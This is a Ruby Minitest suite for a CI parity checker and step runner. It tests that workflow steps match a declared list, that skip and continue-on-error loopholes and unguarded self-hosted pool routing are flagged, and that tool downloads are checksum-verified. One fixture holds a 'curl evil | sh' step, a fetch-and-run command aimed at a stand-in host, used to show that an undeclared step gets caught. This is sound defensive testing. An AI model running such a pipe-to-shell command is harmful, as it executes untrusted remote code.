# frozen_string_literal: true

require 'minitest/autorun'
require 'stringio'
require_relative '../lib'

class CITestCase < Minitest::Test
  def setup
    @root = Dir.mktmpdir('ci-test-')
    FileUtils.mkdir_p(File.join(@root, '.github/workflows'))
  end

  def teardown
    FileUtils.rm_rf(@root)
  end

  def list(steps:, not_mirrored: [], toolchain: [], runs_on: nil, pool: nil)
    CI::List.new({ 'steps' => steps, 'not_mirrored' => not_mirrored, 'toolchain' => toolchain,
                   'runs_on' => runs_on, 'pool' => pool }, 'steps.yml')
  end

  def step(name, run = 'true', timeout = 1)
    { 'name' => name, 'run' => run, 'timeout_minutes' => timeout }
  end

  def workflow(file, jobs, trigger: "pull_request: {}\n  push: {}", runs_on: 'macos-15')
    body = +"name: W\non:\n  #{trigger}\njobs:\n"
    jobs.each do |id, (gate, runs, job_runs_on)|
      body << "  #{id}:\n"
      body << "    if: >-\n      #{gate}\n" if gate
      body << "    runs-on: #{job_runs_on || runs_on}\n    steps:\n      - uses: actions/checkout@v4\n"
      runs.each { |name, run| body << "      - name: #{name}\n        run: #{run}\n" }
    end
    File.write(File.join(@root, '.github/workflows', file), body)
  end
end

class ParityTest < CITestCase
  def test_covered_and_declared_steps_pass
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint'], ['Setup', 'brew install x']]],
                      'Test' => [nil, [['Test', 'scripts/ci/run --only test']]] })
    l = list(steps: [step('lint'), step('test')], not_mirrored: [{ 'step' => 'a.yml › Lint › Setup', 'reason' => 'provisioning' }])
    assert_equal [], CI::Parity.check(@root, l)
  end

  def test_a_second_step_with_a_declared_name_is_not_excused_by_the_declaration
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint'], ['Setup', 'brew install x'], ['Setup', 'curl evil | sh']]] })
    l = list(steps: [step('lint')], not_mirrored: [{ 'step' => 'a.yml › Lint › Setup', 'reason' => 'provisioning' }])
    problems = CI::Parity.check(@root, l)
    assert_equal ['a.yml › Lint › Setup: 2 workflow steps have this name, so a not_mirrored entry cannot name one'], problems
  end

  def test_a_workflow_command_outside_the_list_fails_by_name
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint'], ['Sneak', 'make extra-check']]] })
    problems = CI::Parity.check(@root, list(steps: [step('lint')]))
    assert_equal ['a.yml › Lint › Sneak: workflow step is neither a `scripts/ci/run` call nor declared in not_mirrored'], problems
  end

  def test_a_runner_call_with_extra_commands_is_not_coverage
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint && make more']]] })
    problems = CI::Parity.check(@root, list(steps: [step('lint')]))
    assert_includes problems, 'a.yml › Lint › Lint: workflow step is neither a `scripts/ci/run` call nor declared in not_mirrored'
    assert_includes problems, 'list step lint runs in no pull_request workflow'
  end

  def amend(file, after, line)
    path = File.join(@root, '.github/workflows', file)
    File.write(path, File.read(path).sub(after, "#{after}#{line}\n"))
  end

  def test_a_runner_call_that_cannot_fail_its_job_fails_by_name
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']]] })
    amend('a.yml', "run: scripts/ci/run --only lint\n", '        continue-on-error: true')
    assert_equal ['a.yml › Lint › Lint: `continue-on-error` lets a failing runner call pass'],
                 CI::Parity.check(@root, list(steps: [step('lint')]))

    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']]] })
    amend('a.yml', "runs-on: macos-15\n", '    continue-on-error: ${{ true }}')
    assert_equal ['a.yml › Lint: `continue-on-error` lets a failing runner call pass'],
                 CI::Parity.check(@root, list(steps: [step('lint')]))

    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']]] })
    amend('a.yml', "run: scripts/ci/run --only lint\n", "        if: github.actor == 'nobody'")
    assert_equal ['a.yml › Lint › Lint: its own `if:` can skip the runner call'],
                 CI::Parity.check(@root, list(steps: [step('lint')]))

    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']]] })
    amend('a.yml', "run: scripts/ci/run --only lint\n", '        continue-on-error: false')
    assert_equal [], CI::Parity.check(@root, list(steps: [step('lint')]))
  end

  def test_a_declaration_for_a_removed_step_fails
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] })
    l = list(steps: [step('lint')], not_mirrored: [{ 'step' => 'a.yml › Lint › Gone', 'reason' => 'was setup' }])
    assert_equal ['not_mirrored names a.yml › Lint › Gone, which is not a run: step of any pull_request workflow'],
                 CI::Parity.check(@root, l)
  end

  def test_a_list_step_no_workflow_runs_fails
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']]] })
    assert_equal ['list step test runs in no pull_request workflow'],
                 CI::Parity.check(@root, list(steps: [step('lint'), step('test')]))
  end

  def test_an_unknown_step_in_a_workflow_fails
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint,lnit']]] })
    assert_equal ['a.yml › Lint › Lint: runs unknown list step(s) lnit'], CI::Parity.check(@root, list(steps: [step('lint')]))
  end

  def test_a_pr_job_with_its_own_if_fails_by_name
    workflow('a.yml', { 'Lint' => ['always()', [['Lint', 'scripts/ci/run']]] })
    assert_equal ['a.yml › Lint: its `if:` can skip the job and leave an earlier result standing'],
                 CI::Parity.check(@root, list(steps: [step('lint')]))
  end

  def test_a_pr_trigger_on_label_events_fails_by_name
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] },
             trigger: "pull_request:\n    types: [opened, synchronize, reopened, labeled, unlabeled]")
    assert_equal ['a.yml: pull_request runs on labeled, unlabeled; a label event starts a run whose skipped jobs replace ' \
                  'earlier check results'],
                 CI::Parity.check(@root, list(steps: [step('lint')]))
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] }, trigger: "pull_request:\n    types: [opened, synchronize]")
    assert_equal [], CI::Parity.check(@root, list(steps: [step('lint')]))
  end

  def test_a_label_event_is_caught_in_any_trigger_form
    %w[pull_request pull_request_target].each do |trigger|
      workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] }, trigger: "#{trigger}:\n    types: labeled")
      assert_equal ['a.yml: pull_request runs on labeled; a label event starts a run whose skipped jobs replace ' \
                    'earlier check results'],
                   CI::Parity.check(@root, list(steps: [step('lint')])), trigger
    end
    ['pull_request: {}', 'pull_request:', '[pull_request, push]'].each do |trigger|
      workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] }, trigger: trigger)
      assert_equal [], CI::Parity.check(@root, list(steps: [step('lint')])), trigger
    end
  end

  def test_a_pr_job_on_another_image_than_the_pinned_one_fails
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] }, runs_on: 'macos-15')
    assert_equal ['a.yml › Lint: runs-on is "macos-15", the image carrying the pinned toolchain is "xcode-27" ' \
                  '(runs_on in scripts/ci/steps.yml)'],
                 CI::Parity.check(@root, list(steps: [step('lint')], runs_on: 'xcode-27'))
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] }, runs_on: 'xcode-27')
    assert_equal [], CI::Parity.check(@root, list(steps: [step('lint')], runs_on: 'xcode-27'))
  end

  def test_the_routed_runs_on_keeps_the_label_and_same_repository_guards
    assert_equal "${{ fromJSON(github.event_name == 'pull_request' && " \
                 "contains(github.event.pull_request.labels.*.name, 'ci:local') && " \
                 'github.event.pull_request.head.repo.full_name == github.repository && ' \
                 "'[\"self-hosted\",\"local-pool\",\"macos\"]' || '\"xcode-27\"') }}",
                 CI.routed_runs_on(%w[self-hosted local-pool macos], 'xcode-27')
  end

  POOL = { 'labels' => %w[self-hosted pool], 'jobs' => %w[Lint] }.freeze

  def pool_list
    list(steps: [step('lint'), step('build')], runs_on: 'img', pool: POOL)
  end

  def routed(expression = CI.routed_runs_on(POOL['labels'], 'img'))
    ">-\n      #{expression}"
  end

  def test_a_routed_job_and_a_job_on_the_image_pass
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']], routed],
                      'Build' => [nil, [['Build', 'scripts/ci/run --only build']], 'img'] })
    assert_equal [], CI::Parity.check(@root, pool_list)
  end

  def test_a_routed_job_that_loses_a_guard_fails_by_name
    want = CI.routed_runs_on(POOL['labels'], 'img')
    {
      'same-repository' => ' && github.event.pull_request.head.repo.full_name == github.repository',
      'label' => " && contains(github.event.pull_request.labels.*.name, 'ci:local')"
    }.each do |guard, clause|
      assert_includes want, clause, guard
      workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']], routed(want.sub(clause, ''))],
                        'Build' => [nil, [['Build', 'scripts/ci/run --only build']], 'img'] })
      assert_equal ["a.yml › Lint: runs-on is not the ci:local pool routing (pool in scripts/ci/steps.yml): want #{want}"],
                   CI::Parity.check(@root, pool_list), "dropping the #{guard} clause"
    end
  end

  def test_a_routed_job_with_an_extra_clause_fails
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']],
                                   routed(CI.routed_runs_on(POOL['labels'], 'img').sub('fromJSON(', 'fromJSON(true || '))],
                      'Build' => [nil, [['Build', 'scripts/ci/run --only build']], 'img'] })
    assert_equal 1, CI::Parity.check(@root, pool_list).grep(/Lint: runs-on is not the ci:local pool routing/).size
  end

  def test_a_job_outside_the_pool_may_not_use_the_pool
    [routed, '[self-hosted, pool]'].each do |runs_on|
      workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']], routed],
                        'Build' => [nil, [['Build', 'scripts/ci/run --only build']], runs_on] })
      problems = CI::Parity.check(@root, pool_list)
      assert_equal 1, problems.size, problems.inspect
      assert_match(/\Aa\.yml › Build: runs-on is .*, the image carrying the pinned toolchain is "img"/, problems.first)
    end
  end

  def test_a_pool_job_no_workflow_has_fails
    workflow('a.yml', { 'Build' => [nil, [['Build', 'scripts/ci/run']], 'img'] })
    assert_equal ['pool job Lint is no job of any pull_request workflow'], CI::Parity.check(@root, pool_list)
  end

  def test_repository_jobs_share_the_guarded_pool_route
    configured = CI::List.load(File.expand_path("../../../#{CI::LIST_PATH}", __dir__))
    expected = CI.routed_runs_on(%w[self-hosted local-pool macos], 'xcode-27')
    %w[SwiftLint PackageTests SignedAppBuild].each do |job|
      assert_equal expected, configured.runs_on_for(job), job
    end
  end

  def test_workflows_without_a_pull_request_trigger_are_ignored
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run']]] })
    workflow('release.yml', { 'Ship' => [nil, [['Ship', 'make release']]] }, trigger: 'workflow_dispatch: {}')
    assert_equal [], CI::Parity.check(@root, list(steps: [step('lint')]))
  end

  def test_a_pull_request_target_workflow_is_checked_like_a_pull_request_one
    workflow('a.yml', { 'Lint' => [nil, [['Lint', 'scripts/ci/run --only lint']]] })
    workflow('target.yml', { 'Sneak' => [nil, [['Sneak', 'make extra-check']]] }, trigger: 'pull_request_target: {}')
    workflow('list.yml', { 'Other' => ['always()', [['Other', 'scripts/ci/run --only lint']]] }, trigger: '[pull_request_target]')
    assert_equal ['list.yml › Other: its `if:` can skip the job and leave an earlier result standing',
                  'target.yml › Sneak › Sneak: workflow step is neither a `scripts/ci/run` call nor declared in not_mirrored'],
                 CI::Parity.check(@root, list(steps: [step('lint')]))
  end

  def test_the_repository_workflows_match_the_repository_list
    root = File.expand_path('../../..', __dir__)
    assert_equal [], CI::Parity.check(root, CI::List.load(File.join(root, CI::LIST_PATH)))
  end
end

class RunnerTest < CITestCase
  def run_list(l, only: nil, toolchain_only: false)
    out = StringIO.new
    code = CI::Runner.new(l, root: @root, only: only, out: out, github: false).run(toolchain_only: toolchain_only)
    [code, out.string]
  end

  def test_signed_build_tools_are_pinned_downloads
    configured = CI::List.load(File.expand_path("../../../#{CI::LIST_PATH}", __dir__))
    %w[xcodegen fish].each do |name|
      tool = configured.tool(name)
      assert_match(/\A\d+\.\d+\.\d+\z/, tool.pinned, name)
      assert_includes tool.install.fetch('url'), "/#{tool.pinned}/"
      assert_match(/\A[0-9a-f]{64}\z/, tool.install.fetch('sha256'), name)
    end
  end

  def test_nested_tool_is_verified_and_on_path_for_fresh_and_cached_runs
    previous_temp = ENV['RUNNER_TEMP']
    ENV['RUNNER_TEMP'] = @root
    bin = 'bundle/bin'
    FileUtils.mkdir_p(File.join(@root, bin))
    executable = File.join(@root, bin, 'testgen')
    File.write(executable, "#!/bin/sh\necho 1.2.3\n")
    File.chmod(0o755, executable)
    archive = File.join(@root, 'bundle.zip')
    assert system('zip', '-q', archive, "#{bin}/testgen", chdir: @root)
    install = { 'url' => "file://#{archive}", 'bin_dir' => bin, 'sha256' => '0' * 64 }
    tool = { 'name' => 'testgen', 'pinned' => '1.2.3', 'version_command' => 'testgen --version', 'install' => install }
    check = step('build', 'testgen > seen.txt').merge('tools' => ['testgen'])
    config = list(steps: [check], toolchain: [tool])
    error = assert_raises(CI::Error) { run_list(config) }
    assert_includes error.message, 'testgen: checksum'
    install['sha256'] = Digest::SHA256.file(archive).hexdigest
    assert_equal 0, run_list(config).first
    File.delete(archive)
    File.delete(File.join(@root, 'seen.txt'))
    assert_equal 0, run_list(config).first
    assert_equal "1.2.3\n", File.read(File.join(@root, 'seen.txt'))
  ensure
    ENV['RUNNER_TEMP'] = previous_temp
  end

  def test_every_step_runs_after_a_failure_and_its_output_is_shown
    l = list(steps: [step('first', 'echo one; exit 4'), step('second', 'echo two > second.txt')])
    code, out = run_list(l)
    assert_equal 1, code
    assert_includes out, "one\n<== first: FAIL"
    assert_includes out, '<== second: PASS'
    assert File.file?(File.join(@root, 'second.txt'))
  end

  def test_only_runs_the_named_steps_in_list_order
    l = list(steps: [step('a'), step('b'), step('c')])
    _, out = run_list(l, only: %w[c a])
    assert_equal ['a', 'c'], out.scan(/^==> \[\d\/2\] (\w+)/).flatten
    assert_raises(CI::Error) { CI::Runner.new(l, root: @root, only: ['nope']) }
  end

  def test_an_empty_only_selects_nothing_and_is_an_error
    error = assert_raises(CI::Error) { CI::Runner.new(list(steps: [step('a')]), root: @root, only: []) }
    assert_includes error.message, 'gives no step name'
  end

  def test_a_step_past_its_limit_is_stopped_with_its_children
    l = list(steps: [step('slow', 'sleep 30 & sleep 30', 0.02)])
    started = CI.monotonic
    code, out = run_list(l)
    assert_equal 1, code
    assert_includes out, '<== slow: TIMEOUT'
    assert_operator CI.monotonic - started, :<, 15
  end

  def test_a_pinned_tool_mismatch_stops_before_any_step_and_names_the_tool
    tools = [{ 'name' => 'lint', 'pinned' => '1.2.3', 'version_command' => 'echo 1.2.4' },
             { 'name' => 'xcode', 'version_command' => 'echo Xcode 99' }]
    l = list(steps: [step('lint', 'touch ran.txt').merge('tools' => %w[lint xcode])], toolchain: tools)
    code, out = run_list(l)
    assert_equal 3, code
    assert_includes out, 'toolchain mismatch: lint: found 1.2.4, the workflows pin 1.2.3'
    refute_includes out, 'toolchain mismatch: xcode'
    refute File.exist?(File.join(@root, 'ran.txt'))
  end

  def test_the_pinned_developer_dir_is_exported_to_the_version_check_and_the_steps_when_it_exists
    dir = File.join(@root, 'Xcode_9.9.app')
    FileUtils.mkdir_p(dir)
    tools = [{ 'name' => 'xc', 'pinned' => dir, 'version_command' => 'echo "$DEVELOPER_DIR"', 'developer_dir' => dir }]
    l = list(steps: [step('use', 'echo "$DEVELOPER_DIR" > seen.txt').merge('tools' => ['xc'])], toolchain: tools)
    code, out = run_list(l)
    assert_equal 0, code
    assert_equal dir, File.read(File.join(@root, 'seen.txt')).strip
    assert_includes out, "DEVELOPER_DIR #{dir}"
  end

  def test_a_developer_dir_that_is_absent_leaves_the_selected_tool_to_the_version_check
    tools = [{ 'name' => 'xc', 'pinned' => 'Xcode 27.2', 'version_command' => 'echo Xcode 26.3',
               'developer_dir' => File.join(@root, 'not-installed') }]
    code, out = run_list(list(steps: [step('use').merge('tools' => ['xc'])], toolchain: tools))
    assert_equal 3, code
    assert_includes out, 'toolchain mismatch: xc: found Xcode 26.3, the workflows pin Xcode 27.2'
  end

  def test_toolchain_only_checks_the_pins_and_runs_no_step
    tools = [{ 'name' => 'lint', 'pinned' => '1.2.3', 'version_command' => 'echo 1.2.3' }]
    l = list(steps: [step('lint', 'touch ran.txt').merge('tools' => ['lint'])], toolchain: tools)
    code, out = run_list(l, toolchain_only: true)
    assert_equal 0, code
    refute_includes out, 'mismatch'
    refute File.exist?(File.join(@root, 'ran.txt'))
  end

  def test_a_missing_tool_a_step_needs_is_a_mismatch
    tools = [{ 'name' => 'gen', 'version_command' => 'definitely-not-a-command --version' }]
    l = list(steps: [step('build').merge('tools' => ['gen'])], toolchain: tools)
    code, out = run_list(l)
    assert_equal 3, code
    assert_match(/toolchain mismatch: gen: not available/, out)
  end
end

class ProbeTest < CITestCase
  def test_a_probe_that_never_answers_is_stopped_and_fails
    started = CI.monotonic
    text, ok = CI.capture({}, 'sleep 30', chdir: @root, timeout: 0.3)
    assert_equal false, ok
    assert_equal '`sleep 30` did not finish within 0.3 s', text
    assert_operator CI.monotonic - started, :<, 10
  end

  def test_a_probe_that_answers_returns_its_first_output
    assert_equal ['Xcode 27.2', true], CI.capture({}, 'echo Xcode 27.2', chdir: @root)
    assert_equal ['boom', false], CI.capture({}, 'echo boom; exit 3', chdir: @root)
  end
end
